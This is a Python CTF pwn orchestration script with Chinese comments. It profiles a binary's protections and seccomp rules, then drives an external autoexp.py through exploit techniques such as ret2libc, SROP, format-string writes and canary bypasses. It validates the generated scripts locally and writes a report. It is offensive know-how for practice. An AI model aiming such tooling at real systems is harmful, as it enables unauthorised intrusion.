#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# pwnflow — 把 IntelPwn 侦察 + autoexp 生成/验证串成一条流水线
# 用法:
#   pwnflow ./pwn
#   pwnflow ./pwn --libc ./libc.so.6
#   pwnflow ./pwn --padding 72 --no-intelpwn
#   pwnflow ./pwn --remote node4.buuoj.cn:12345
# 输出: exploit_<名字>.py + pwnflow_<名字>.md
from pwn import *
import argparse, os, re, subprocess, sys

try:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))   # 不生成 core 文件
except Exception:
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
# 优先用仓库/安装目录旁边的 autoexp.py，其次是旧布局 ~/tools；可用 AUTOEXP 覆盖
AUTOEXP = os.environ.get("AUTOEXP") or next(
    (p for p in (os.path.join(HERE, "autoexp.py"),
                 os.path.expanduser("~/tools/autoexp.py")) if os.path.exists(p)),
    os.path.join(HERE, "autoexp.py"))
INTELPWN = os.environ.get("INTELPWN", os.path.expanduser("~/tools/intelpwn/intelpwn.py"))
PY = sys.executable
WIN_KEYS = ("win", "fun", "backdoor", "getshell", "callsystem", "shell", "flag")

def find_win(elf):
    for k in WIN_KEYS:
        for name in elf.symbols:
            if name.lower() == k:
                return name
    for name in elf.symbols:
        if any(k in name.lower() for k in WIN_KEYS):
            return name
    return None

def seccomp_blocked(binary):
    """返回 True=execve 被禁，False=放行，None=未知（工具缺失/输出无法解析）。

    逐行解析 seccomp-tools dump：只有同一行出现 ALLOW 且含 execve/0x3b
    才算放行（同 autoexp.py 的 seccomp_check）。
    """
    try:
        r = subprocess.run(["seccomp-tools", "dump", binary],
                           capture_output=True, text=True, timeout=15)
    except Exception:
        return None
    text = r.stdout + r.stderr
    if "sys_number" not in text and "seccomp" not in text.lower():
        return None
    allow_execve = False
    last_return = ""
    for line in text.splitlines():
        if "return" in line:
            last_return = line
        if "ALLOW" in line and ("execve" in line or "0x0000003b" in line):
            allow_execve = True
    default_allow = "ALLOW" in last_return
    return (not allow_execve) and (not default_allow)

def recon(elf, binary, sc_blocked=None):
    funcs = list(elf.plt) if elf.plt else []
    if sc_blocked is True:
        print("[RECON] seccomp: execve blocked -> 需要 ORW（seccomp-orw）")
    elif sc_blocked is None:
        print("[RECON] seccomp: 未确认（seccomp-tools 不可用或输出无法解析），"
              "seccomp-orw 候选未加入")
    print(f"[RECON] {elf.arch}/{elf.bits}bit PIE={elf.pie} Canary={elf.canary} "
          f"NX={elf.nx} RELRO={elf.relro}")
    print(f"[RECON] PLT: {funcs}")

def candidates(elf, libc, args, sc_blocked=False):
    """按优先级给出可尝试的模式，越前面越简单。"""
    out = []
    win = find_win(elf)
    if (args.write_addr is not None and args.write_value is not None
            and args.write_offset is not None):
        out.append(("fmt-write", [
            "--write-addr", hex(args.write_addr),
            "--write-value", hex(args.write_value),
            "--write-offset", str(args.write_offset),
            "--write-size", args.write_size,
            "--numbwritten", str(args.numbwritten),
            "--cmd", args.cmd, "--success", args.success,
            "--loader", args.loader, "--libdir", args.libdir,
        ]))
    # 显式给出菜单 + strlen 追加写参数时，优先走这条
    if (args.menu_first >= 0 and args.menu_second >= 0 and args.menu_exit >= 0
            and args.first_len and args.saved_rip_offset):
        extra = [
            "--menu-first", str(args.menu_first),
            "--menu-second", str(args.menu_second),
            "--menu-exit", str(args.menu_exit),
            "--first-len", hex(args.first_len),
            "--saved-rip-offset", hex(args.saved_rip_offset),
            "--first-prompt", args.first_prompt,
            "--second-prompt", args.second_prompt,
            "--cmd", args.cmd, "--success", args.success,
        ]
        if args.target_addr:
            extra += ["--target-addr", args.target_addr]
        elif win:
            extra += ["--symbol", win, "--target-offset", hex(args.target_offset)]
        if args.target_addr or win:
            out.append(("strlen-append", extra))
    if sc_blocked:
        out.append(("seccomp-orw", [
            "--orw-path", args.orw_path, "--max-input", str(args.max_input),
            "--loader", args.loader, "--libdir", args.libdir,
            "--success", args.success,
        ]))
    # Canary 题：需要人工给 padding（自动探测会被 canary 干扰）
    if elf.canary and not args.padding:
        print("[*] canary 模式需人工给 --padding，已跳过 canary 候选")
    if elf.canary and args.padding:
        if "fork" in (elf.plt or {}) and "read" in (elf.plt or {}) and win:
            out.append(("fork-canary", [
                "--symbol", win, "--loader", args.loader, "--libdir", args.libdir,
                "--canary-bytes", str(args.canary_bytes),
                "--junk-words", str(args.junk_words),
                "--success", args.success,
            ]))
        if elf.pie and "printf" in (elf.plt or {}):
            out.append(("canary-s-pie", [
                "--target-byte", args.target_byte,
                "--leak-prompt", args.leak_prompt,
                "--echo-prompt", args.echo_prompt,
                "--success", args.success,
            ]))
        elif win and "printf" in (elf.plt or {}):
            out.append(("canary-fmt", [
                "--symbol", win, "--success", args.success,
                "--leak-idx", str(args.leak_idx),
            ]))
        if args.libc and args.libc != "auto" and "puts" in (elf.plt or {}):
            try:
                if ROP(elf).find_gadget(["pop rdi", "ret"]):
                    out.append(("canary-ret2libc", [
                        "--libc", args.libc, "--leak-idx", str(args.leak_idx),
                        "--loader", args.loader, "--libdir", args.libdir,
                        "--success", args.success,
                    ]))
            except Exception:
                pass
            if "__stack_chk_fail" in (elf.got or {}):
                out.append(("canary-got", [
                    "--symbol", win, "--got-sym", args.got_sym,
                    "--fmt-idx", str(args.fmt_idx),
                    "--loader", args.loader, "--libdir", args.libdir,
                    "--success", args.success,
                ]))
    if not elf.pie and win:
        out.append(("ret2win", ["--symbol", win]))
    if not elf.pie:
        try:
            if ROP(elf).find_gadget(["pop rdi", "ret"]):
                # 没给 libc 时走本地库自动匹配
                out.append(("ret2libc", [] if libc else ["--libc", "auto"]))
        except Exception:
            pass
        if "read" in (elf.got or {}) and "system" in (elf.got or {}):
            out.append(("ret2csu", []))
            # srop 与 ret2csu 同条件：autoexp 会自动找 pop rax; syscall，
            # 找不到时干净退出，不用提前传 --pop-rax/--syscall
            out.append(("srop", []))
    if elf.pie and "read" in (elf.plt or {}) and win:
        out.append(("pie-partial", ["--symbol", win]))
    if (elf.pie and "printf" in (elf.got or {})
            and elf.relro != "Full"):
        target = "system" if ("system" in (elf.plt or {}) or "system" in elf.symbols) else win
        if target:
            out.append(("pie-leak-fmt", [
                "--target-got", "printf", "--target-sym", target,
                "--success", args.success,
            ]))
    if args.win_idx and args.padding and win and "printf" in (elf.plt or {}):
        extra = [
            "--win-idx", str(args.win_idx), "--leak-prompt", args.leak_prompt,
            "--length-prompt", args.length_prompt,
            "--payload-prompt", args.payload_prompt,
            "--success", args.success,
        ]
        if args.guard_idx:
            extra += ["--guard-idx", str(args.guard_idx),
                      "--guard-offset", hex(args.guard_offset)]
        out.append(("fmt-leak-win", extra))
    if not elf.pie and "printf" in (elf.plt or {}) and "system" in (elf.plt or {}):
        out.append(("fmtstr", []))
    if (elf.bits == 32 and (args.libc or args.libc_ver) and args.libc != "auto"
            and "printf" in (elf.got or {}) and "system" not in (elf.plt or {})):
        libc_args = (["--libc", args.libc] if args.libc
                     else ["--libc-ver", args.libc_ver])
        out.append(("fmt-libc32", libc_args + [
            "--loader", args.loader,
            "--libdir", args.libdir, "--success", args.success,
        ]))
    return out

def run_autoexp(binary, mode, extra, libc, padding, out, loader="", libdir="", libc_ver=""):
    if not os.path.exists(AUTOEXP):
        return False, f"[DIAG] 缺少工具：没找到 autoexp.py（{AUTOEXP}）；用 AUTOEXP=/path/to/autoexp.py 指定", None
    cmd = [PY, AUTOEXP, binary, "--mode", mode, "--out", out, "--run"] + extra
    if libc:
        cmd += ["--libc", libc]
    if libc_ver:
        cmd += ["--libc-ver", libc_ver]
    if loader:
        cmd += ["--loader", loader]
    if libdir:
        cmd += ["--libdir", libdir]
    if mode not in ("fmtstr", "fmt-libc32", "pie-leak-fmt", "strlen-append", "fmt-write"):
        cmd += ["--padding", str(padding)] if padding else ["--auto-pad"]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
    except subprocess.TimeoutExpired:
        return False, "[DIAG] 超时：autoexp 600s 未结束", None
    text = r.stdout + r.stderr
    ok = "本地 PASS" in text
    m = re.search(r"\[OK\] (?:align|delta|fmt offset)=(\d+)", text)
    return ok, text, (int(m.group(1)) if m else None)

def run_intelpwn(binary, libc):
    """可选：IntelPwn 侦察报告，不采用它生成的脚本。"""
    if not os.path.exists(INTELPWN):
        return f"[未安装] 没找到 IntelPwn（{INTELPWN}），跳过侦察；它不在本仓库内，可加 --no-intelpwn 关闭"
    cmd = [PY, INTELPWN, "analyze", binary, "--no-exploit"]
    if libc:
        cmd += ["--libc", libc]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
    except subprocess.TimeoutExpired:
        return "[超时] IntelPwn 300s 未结束"
    return (r.stdout + r.stderr)

def main():
    ap = argparse.ArgumentParser(description="IntelPwn + autoexp 组合流水线")
    ap.add_argument("binary")
    ap.add_argument("--libc")
    ap.add_argument("--libc-ver", default="",
                    help="按版本从 libc-offsets.json 选 libc（如 2.31-0ubuntu9.9）")
    ap.add_argument("--padding", type=int)
    ap.add_argument("--remote", help="host:port（只写进报告，本地验证照常）")
    ap.add_argument("--no-intelpwn", action="store_true")
    ap.add_argument("--target-byte", default="0x3f", help="canary-s-pie 的目标低字节")
    ap.add_argument("--success", default="", help="非 shell 题的成功字符串")
    ap.add_argument("--leak-prompt", default="Input your Name:")
    ap.add_argument("--echo-prompt", default="Hello ")
    ap.add_argument("--leak-idx", type=int, default=0)
    ap.add_argument("--got-sym", default="__stack_chk_fail")
    ap.add_argument("--fmt-idx", type=int, default=7)
    ap.add_argument("--junk-words", type=int, default=3)
    ap.add_argument("--canary-bytes", type=int, default=3)
    ap.add_argument("--orw-path", default="/flag")
    ap.add_argument("--max-input", type=lambda x: int(x, 0), default=0)
    ap.add_argument("--loader", default="", help="32 位题的 ld-linux.so.2")
    ap.add_argument("--libdir", default="", help="ld 的 --library-path")
    ap.add_argument("--write-addr", type=lambda x: int(x, 0), default=None,
                    help="fmt-write: 目标地址")
    ap.add_argument("--write-value", type=lambda x: int(x, 0), default=None,
                    help="fmt-write: 写入值")
    ap.add_argument("--write-offset", type=int, default=None,
                    help="fmt-write: 格式串参数下标")
    ap.add_argument("--write-size", default="byte",
                    help="fmt-write/fmtstr: byte/short/int/long")
    ap.add_argument("--numbwritten", type=int, default=0,
                    help="fmt-write/fmtstr: numbwritten")
    ap.add_argument("--win-idx", type=int, default=0,
                    help="fmt-leak-win: 泄漏 win 的 %%N$p 下标")
    ap.add_argument("--guard-idx", type=int, default=0,
                    help="fmt-leak-win: 泄漏 guard 的 %%N$p 下标")
    ap.add_argument("--guard-offset", type=lambda x: int(x, 0), default=0,
                    help="fmt-leak-win: buf 到 guard 槽的偏移")
    ap.add_argument("--length-prompt", default="",
                    help="fmt-leak-win: 长度输入前的提示")
    ap.add_argument("--payload-prompt", default="",
                    help="fmt-leak-win: payload 输入前的提示")
    ap.add_argument("--menu-first", type=int, default=-1,
                    help="strlen-append: 第一次 read 前的菜单数字")
    ap.add_argument("--menu-second", type=int, default=-1,
                    help="strlen-append: 第二次 read 前的菜单数字")
    ap.add_argument("--menu-exit", type=int, default=-1,
                    help="strlen-append: 退出循环的菜单数字")
    ap.add_argument("--first-len", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 第一次 read 的长度")
    ap.add_argument("--saved-rip-offset", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: buf 到 saved RIP 的偏移")
    ap.add_argument("--target-addr", default="",
                    help="strlen-append: 目标地址（如 0x40072b）")
    ap.add_argument("--target-offset", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 符号+偏移")
    ap.add_argument("--first-prompt", default="",
                    help="strlen-append: 第一次 read 前的提示")
    ap.add_argument("--second-prompt", default="",
                    help="strlen-append: 第二次 read 前的提示")
    ap.add_argument("--cmd", default="id; echo __PWNED__",
                    help="strlen-append: 起 shell 后执行的命令")
    args = ap.parse_args()
    if args.remote:
        parts = args.remote.split(":")
        if len(parts) != 2 or not parts[0] or not parts[1].isdigit():
            ap.error("--remote 必须是 host:port（如 node4.buuoj.cn:12345），port 为数字")

    elf = ELF(args.binary, checksec=False)
    sc_blocked = seccomp_blocked(args.binary)
    recon(elf, args.binary, sc_blocked)
    name = os.path.basename(args.binary)
    out = f"exploit_{name}.py"
    report = f"pwnflow_{name}.md"

    intel = ""
    intel_report = None
    if not args.no_intelpwn and not os.path.exists(INTELPWN):
        print(f"[1/3] 未安装 IntelPwn（{INTELPWN}），跳过侦察；需要时用 --no-intelpwn 显式关闭")
    elif not args.no_intelpwn:
        print("[1/3] IntelPwn 侦察中 ...")
        intel = run_intelpwn(args.binary, args.libc)
        intel_report = f"pwnflow_{name}.intelpwn.txt"
        with open(intel_report, "w") as f:
            f.write(intel)
        for line in intel.splitlines():
            if "EXPLOITABLE" in line or "padding" in line.lower():
                print("  " + line.strip()[:120])

    cands = candidates(elf, args.libc, args, sc_blocked is True)
    print(f"[2/3] 候选路线: {[c[0] for c in cands] or '无'}")
    results, used, align = [], None, None
    removed_stale = False
    for mode, extra in cands:
        print(f"[3/3] 尝试 {mode} ...")
        # 各候选共用同一个 --out：记下尝试前的文件状态，失败后删掉本次
        # 生成的残留脚本，避免被误当成可用 exploit（之前成功跑出的
        # 脚本若本次没被重写，不动它）
        before = os.path.getmtime(out) if os.path.exists(out) else None
        ok, text, a = run_autoexp(args.binary, mode, extra, args.libc, args.padding, out,
                                  loader=args.loader, libdir=args.libdir,
                                  libc_ver=args.libc_ver)
        results.append((mode, ok, a))
        if ok:
            used, align = mode, a
            print(f"  -> {mode} PASS (align/delta={a})")
            break
        print(f"  -> {mode} 未通过")
        if os.path.exists(out) and (before is None
                                    or os.path.getmtime(out) != before):
            try:
                os.remove(out)
                removed_stale = True
            except OSError:
                pass
        shown = False
        for line in text.splitlines():
            if line.startswith("[DIAG]") or line.startswith("[HINT]"):
                print("    " + line.strip())
                shown = True
        if not shown and text.strip() and len(text.strip().splitlines()) <= 3:
            # 短失败消息（如工具缺失/超时）没有 DIAG/HINT 前缀时也原样打印
            for line in text.strip().splitlines():
                print("    " + line.strip())

    with open(report, "w") as f:
        f.write(f"# pwnflow: {name}\n\n")
        f.write("| 项目 | 值 |\n|---|---|\n")
        f.write(f"| 架构 | {elf.arch}/{elf.bits} |\n| PIE | {elf.pie} |\n")
        f.write(f"| Canary | {elf.canary} |\n| NX | {elf.nx} |\n| RELRO | {elf.relro} |\n\n")
        f.write("| 尝试 | 结果 | 相位 |\n|---|---|---|\n")
        for mode, ok, a in results:
            f.write(f"| {mode} | {'PASS' if ok else 'FAIL'} | {a if a is not None else '-'} |\n")
        f.write("\n")
        if used:
            f.write(f"结论：`{used}` 本地 PASS，脚本 `{out}`。\n\n")
            f.write("```bash\n")
            if args.remote:
                host, port = args.remote.split(":")
                f.write(f"ALIGN={align} HOST={host} PORT={port} python3 {out} {args.binary}\n")
            else:
                f.write(f"python3 {out} {args.binary}\n")
            f.write("```\n")
        else:
            if intel_report:
                f.write(f"结论：当前模式都未通过，看 `{intel_report}` 和 DIAG 输出。\n")
            else:
                f.write("结论：当前模式都未通过，看 DIAG 输出。\n")
            if removed_stale:
                f.write(f"注意：失败候选生成的 `{out}` 已删除，避免误用。\n")

    print(f"[+] 报告: {report}")
    sys.exit(0 if used else 1)

if __name__ == "__main__":
    main()
